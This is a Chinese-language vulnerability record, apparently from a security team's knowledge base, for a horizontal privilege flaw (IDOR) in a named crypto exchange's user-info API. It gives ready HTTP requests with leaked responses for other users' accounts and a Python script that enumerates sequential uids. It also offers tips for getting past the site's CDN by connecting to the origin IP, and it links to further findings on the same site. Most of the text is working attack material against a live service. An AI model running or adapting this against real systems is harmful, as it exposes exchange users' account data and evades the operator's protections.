# zke.com /fe-co-api/get_user_info 水平越权（IDOR）

## 结论

`GET /fe-co-api/get_user_info` 以 query 参数 `originUid` 决定"查谁"，`exchange-token` 只用于判断"是否登录"，
**不校验 token 主体 uid 与 originUid 是否一致**。任意普通登录用户可读任意 uid 的用户级数据，uid 连续可枚举。

泄露字段（实测回显）：`uid`、`count`、`contractCount`、`agentFlag`、`bonusCoin`、`bonusAmount`、
`yesterdayAmount`、`companyId`。

## 前置条件

1. 一个任意自注册普通用户账号（本例由注册流程取得，主体 uid=35517352），无需管理员、无需目标账号。
2. 该账号的 `exchange-token`（64 位 hex）。该令牌就是全部会话凭据，**不需要 Cookie**。
3. `companyId` 与目标站点租户一致（本例 `1714`）。

## 请求

### 基线：读自己

```http
GET /fe-co-api/get_user_info?originUid=35517352&companyId=1714 HTTP/1.1
Host: www.zke.com
exchange-token: <REDACTED>
exchange-client: pc
exchange-language: en_US
Origin: https://www.zke.com
```

```
HTTP/1.1 200
{"code":"0","data":{"uid":35517352,"count":0,"contractCount":0,"agentFlag":0,"bonusAmount":0,"companyId":1714}}
```

### 越权：换 originUid 读他人

```http
GET /fe-co-api/get_user_info?originUid=870712&companyId=1714 HTTP/1.1
Host: www.zke.com
exchange-token: <REDACTED>
exchange-client: pc
exchange-language: en_US
Origin: https://www.zke.com
```

```
HTTP/1.1 200
{"code":"0","data":{"uid":870712,"count":3,"contractCount":3,"agentFlag":0,"bonusCoin":"USDT","companyId":1714}}
```

```http
GET /fe-co-api/get_user_info?originUid=33938692&companyId=1714 HTTP/1.1
Host: www.zke.com
exchange-token: <REDACTED>
```

```
HTTP/1.1 200
{"code":"0","data":{"uid":33938692,"count":5,"contractCount":5,...}}
```

### 阴性对照（必做）

```http
GET /fe-co-api/get_user_info?originUid=870712&companyId=1714 HTTP/1.1
Host: www.zke.com
（不带 exchange-token）
```

```
HTTP/1.1 200
{"code":"10002","data":null,"msg":"User is not logged in"}
```

```
随机 64 位 token → {"code":"100106","data":null,"msg":"User does not exist"}
```

## 判据

同时满足才算成立：

1. `code == "0"`，且 `data.uid` 等于**请求里填的** originUid（不是自己的 uid）；
2. 至少两个不同他人 uid 返回的 `count/contractCount` 数值不同 → 排除固定回显、缓存命中；
3. 去掉 token → `10002 User is not logged in`，随机 token → `100106 User does not exist`
   → 证明是"已登录普通用户"的水平越权，不是匿名公开接口。

## 批量枚举脚本（受控，串行限速）

```python
#!/usr/bin/env python3
# 只读，串行，间隔 1s；不要并发压测
import json, time, requests

BASE   = "https://www.zke.com"
TOKEN  = "<REDACTED>"   # 任意普通用户的 exchange-token
TENANT = "1714"         # 与站点一致
H = {
    "exchange-token": TOKEN,
    "exchange-client": "pc",
    "exchange-language": "en_US",
    "Origin": BASE,
    "User-Agent": "Mozilla/5.0",
}

def get(uid):
    r = requests.get(f"{BASE}/fe-co-api/get_user_info",
                     params={"originUid": uid, "companyId": TENANT},
                     headers=H, timeout=15, proxies={"http": None, "https": None})
    try:
        j = r.json()
    except Exception:
        return {"_http": r.status_code, "_raw": r.text[:120]}
    return j

def probe(uids):
    out = []
    for uid in uids:
        j = get(uid)
        d = j.get("data") or {}
        ok = j.get("code") == "0" and str(d.get("uid")) == str(uid)
        out.append({"originUid": uid, "hit": ok, "code": j.get("code"),
                    "count": d.get("count"), "contractCount": d.get("contractCount"),
                    "agentFlag": d.get("agentFlag")})
        time.sleep(1.0)
    return out

if __name__ == "__main__":
    import sys
    uids = [int(x) for x in sys.argv[1:]] or [35517352, 870712, 33938692]
    print(json.dumps(probe(uids), ensure_ascii=False, indent=2))
```

## 失败 / 假阴性常见原因

| 现象 | 原因与处置 |
|---|---|
| `code=10002 User is not logged in` | 没带 `exchange-token`，或 token 已过期/被注销；重新登录取新 token |
| `code=100106 User does not exist` | token 值拼错/被截断，用完整 64 位 hex |
| `code=0` 但 `data.uid` 不等于请求的 originUid | `companyId` 不是目标租户，或该 uid 不属于本租户；换回正确 companyId |
| 403 / HTML 挑战页 / 空响应 | 走了会改写或缓存的代理，或被 CDN 限速；`--noproxy '*'` 直连，必要时钉源站 IP + Host/SNI（见 kb#14980） |
| 多个 uid 返回完全相同数值 | 命中 CDN 缓存，加去缓存参数或直连源站重测 |
| 返回 `data:null` 但 `code=0` | 校验目标 uid 确实存在于该租户，或该 uid 已被注销 |

## 关联

- 同站点源站直连绕过 CDN 的手法：kb `zke-origin-ingress-direct-13.113.110.183-bypass-cloudflare-w`
- 同站点其它已确认问题：`zke-achvirtualcard-postmessage-no-origin-open-redirect-js-si`